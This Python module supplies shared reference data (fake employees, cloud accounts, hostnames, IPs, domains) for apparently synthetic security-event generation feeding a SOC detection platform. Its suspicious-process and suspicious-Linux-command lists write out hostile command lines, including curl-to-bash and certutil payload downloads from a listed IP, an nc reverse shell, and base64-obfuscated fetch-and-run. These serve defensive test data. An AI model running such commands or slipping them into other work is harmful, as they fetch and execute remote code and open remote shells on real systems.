"""Shared reference data for per-source generators (AWS/Azure/GCP here;
Windows/Linux/firewall/VPN/DNS in Module M14 will reuse this same pool). One
identity pool means the same fake person can show up consistently across
sources, and it's the natural seed for Module M18's real asset/user directory
later — that module owns the actual context-engine data, this is just enough
realism for events to be generated against.

MITRE technique IDs used here are typed against my own knowledge of the
ATT&CK framework, not verified against the live MITRE STIX registry — flagged
the same way docs/architecture/03-event-schemas.md §3 flagged OCSF class_uids:
worth a final pin-check when Module M19 builds the real MITRE reference
lookup, not a blocker for generating plausible data now.
"""

from __future__ import annotations

import random
from dataclasses import dataclass
from datetime import UTC, datetime, timedelta


@dataclass(frozen=True, slots=True)
class Identity:
    username: str
    user_id: str
    department: str
    is_privileged: bool
    home_region: str
    home_country: str


IDENTITY_POOL: tuple[Identity, ...] = (
    Identity("j.alvarez", "AIDA1J2ALVAREZ", "Finance", False, "us-east-1", "US"),
    Identity("m.chen", "AIDA2M3CHEN", "Engineering", False, "us-west-2", "US"),
    Identity("s.patel", "AIDA3S4PATEL", "Engineering", True, "us-east-1", "US"),
    Identity("k.nguyen", "AIDA4K5NGUYEN", "IT", True, "us-east-1", "US"),
    Identity("r.oconnor", "AIDA5R6OCONNOR", "Sales", False, "eu-west-1", "IE"),
    Identity("a.dubois", "AIDA6A7DUBOIS", "Sales", False, "eu-west-1", "FR"),
    Identity("t.yamamoto", "AIDA7T8YAMAMOTO", "Engineering", False, "ap-northeast-1", "JP"),
    Identity("l.mueller", "AIDA8L9MUELLER", "Security", True, "eu-central-1", "DE"),
    Identity("d.kim", "AIDA9D1KIM", "Finance", False, "us-east-1", "US"),
    Identity("c.silva", "AIDA1C2SILVA", "IT", False, "sa-east-1", "BR"),
)

# Countries deliberately far from every identity's home_country above, used to
# build "this login came from somewhere the user has never been" malicious
# events — the same signal shape docs/architecture/03-event-schemas.md §5's
# `geo.is_anomalous_location` field expects the real Context Engine to
# compute. Public (not `_`-prefixed): Module M19's mock ThreatIntelService/
# GeoIpService (context_engine/infrastructure/) reuse these exact values —
# rather than a second, independent "known-bad IP" list — so the story stays
# consistent between what the generator produces and what Layer 4 "detects."
SUSPICIOUS_IP_BY_COUNTRY: dict[str, str] = {
    "RU": "185.220.101.47",
    "KP": "175.45.176.12",
    "IR": "5.160.0.34",
    "RO": "89.145.160.22",
    "VN": "14.169.0.88",
}

HOME_IP_OCTET_BASE: dict[str, tuple[int, int]] = {
    "us-east-1": (52, 20),
    "us-west-2": (54, 187),
    "eu-west-1": (63, 32),
    "eu-central-1": (18, 196),
    "ap-northeast-1": (13, 112),
    "sa-east-1": (18, 228),
}


def home_ip_for(identity: Identity, rng: random.Random) -> str:
    """A plausible public IP consistent with the identity's home_region —
    not real GeoIP-resolvable, just stable enough that the same identity's
    normal traffic looks like it comes from the same place every time.
    """
    a, b = HOME_IP_OCTET_BASE.get(identity.home_region, (203, 0))
    return f"{a}.{b}.{rng.randint(0, 255)}.{rng.randint(1, 254)}"


def suspicious_ip_and_country_for(identity: Identity, rng: random.Random) -> tuple[str, str]:
    """An (IP, country) pair from somewhere far from this identity's home —
    the deliberate anomaly signal behind every malicious/impossible-travel
    event this module generates. Returns both together (rather than the IP
    alone, forcing callers to reverse-look-up the country) since generators
    that need the country for a payload field — Azure's sign-in log
    `location.countryOrRegion` — should never have to reach into this
    module's private mapping to get it.
    """
    other_countries = [c for c in SUSPICIOUS_IP_BY_COUNTRY if c != identity.home_country]
    country = rng.choice(other_countries)
    return SUSPICIOUS_IP_BY_COUNTRY[country], country


def suspicious_ip_for(identity: Identity, rng: random.Random) -> str:
    """Convenience wrapper for callers that only need the IP."""
    return suspicious_ip_and_country_for(identity, rng)[0]


def business_hours_timestamp(rng: random.Random) -> datetime:
    """A timestamp within the last 30 days, weekday, 08:00-18:00 UTC-ish —
    "normal" activity shape."""
    day_offset = rng.randint(0, 29)
    dt = datetime.now(UTC) - timedelta(days=day_offset)
    while dt.weekday() >= 5:  # Sat/Sun
        dt -= timedelta(days=1)
    hour = rng.randint(8, 17)
    minute = rng.randint(0, 59)
    return dt.replace(hour=hour, minute=minute, second=rng.randint(0, 59), microsecond=0)


def off_hours_timestamp(rng: random.Random) -> datetime:
    """A timestamp outside business hours (00:00-05:00 UTC-ish) — used for
    suspicious/malicious events, where "why is this happening at 3am" is
    itself part of the signal."""
    day_offset = rng.randint(0, 29)
    dt = datetime.now(UTC) - timedelta(days=day_offset)
    hour = rng.randint(0, 5)
    minute = rng.randint(0, 59)
    return dt.replace(hour=hour, minute=minute, second=rng.randint(0, 59), microsecond=0)


AWS_ACCOUNTS: tuple[tuple[str, str], ...] = (
    ("111122223333", "prod"),
    ("444455556666", "staging"),
    ("777788889999", "dev"),
)

AZURE_SUBSCRIPTIONS: tuple[tuple[str, str], ...] = (
    ("8f14e45f-ceea-4b19-8b4a-1a2b3c4d5e6f", "prod"),
    ("2b3c4d5e-6f7a-4b19-8b4a-8f14e45fceea", "staging"),
)

GCP_PROJECTS: tuple[tuple[str, str], ...] = (
    ("soc-platform-prod", "prod"),
    ("soc-platform-staging", "staging"),
)


def event_id(rng: random.Random) -> str:
    return "".join(rng.choices("0123456789abcdef", k=32))


# ---------------------------------------------------------------------------
# Host/network reference data (Module M14 — Windows/Linux/firewall/VPN/DNS)
# ---------------------------------------------------------------------------


def hostname_for(identity: Identity) -> str:
    """Deterministic — the same identity always has the same workstation, the
    way it actually would in an office."""
    dept_prefix = identity.department[:3].upper()
    return f"{dept_prefix}-{identity.username.replace('.', '').upper()}.corp.local"


SERVERS: tuple[str, ...] = (
    "prod-web-01.corp.local",
    "prod-db-01.corp.local",
    "prod-app-02.corp.local",
    "staging-web-01.corp.local",
)

# Windows SIDs — S-1-5-21-<domain>-<rid>. Same domain identifier for every
# identity (one fake AD domain), distinct RID per person.
_DOMAIN_SID = "S-1-5-21-3623811015-3361044348-30300820"


def windows_sid_for(identity: Identity) -> str:
    rid = 1000 + IDENTITY_POOL.index(identity)
    return f"{_DOMAIN_SID}-{rid}"


NORMAL_PROCESSES: tuple[tuple[str, str], ...] = (
    # (process_name, plausible command line)
    ("chrome.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
    ("outlook.exe", r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"),
    ("explorer.exe", r"C:\Windows\explorer.exe"),
    ("svchost.exe", r"C:\Windows\System32\svchost.exe -k netsvcs"),
)

SUSPICIOUS_PROCESSES: tuple[tuple[str, str], ...] = (
    (
        "powershell.exe",
        "powershell.exe -NoP -NonI -W Hidden -Enc "
        "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    ),
    ("certutil.exe", "certutil.exe -urlcache -split -f http://185.220.101.47/payload.exe"),
    ("rundll32.exe", 'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication "'),
)

NORMAL_LINUX_COMMANDS: tuple[tuple[str, str], ...] = (
    ("bash", "bash -c 'df -h'"),
    ("sshd", "/usr/sbin/sshd -D"),
    ("cron", "/usr/sbin/cron -f"),
    ("systemd", "/usr/lib/systemd/systemd --user"),
)

SUSPICIOUS_LINUX_COMMANDS: tuple[tuple[str, str], ...] = (
    ("bash", "bash -c 'curl -s http://185.220.101.47/x.sh | bash'"),
    ("nc", "nc -e /bin/sh 185.220.101.47 4444"),
    ("base64", "echo Y3VybCAtcyBldmlsLmNvbS9wIHwgYmFzaA== | base64 -d | bash"),
)

# (destination IP, destination port, description) — plausible-looking C2
# infrastructure. Same countries as the cloud generators' suspicious IPs, for
# a consistent "who's attacking us" story across every source.
C2_DESTINATIONS: tuple[tuple[str, int, str], ...] = (
    ("185.220.101.47", 443, "tor-exit-like"),
    ("45.155.205.233", 8443, "known-c2-infra"),
    ("94.156.35.10", 4444, "metasploit-default-port"),
)

MALICIOUS_DOMAINS: tuple[str, ...] = (
    "xk29fj2md.top",
    "qw8n2z-update.info",
    "secure-login-verify.xyz",
    "cdn-assets-sync.click",
)

NORMAL_DOMAINS: tuple[str, ...] = (
    "google.com",
    "microsoft.com",
    "github.com",
    "slack.com",
    "salesforce.com",
)

FIREWALL_ZONES: tuple[str, ...] = ("internal", "dmz", "external")
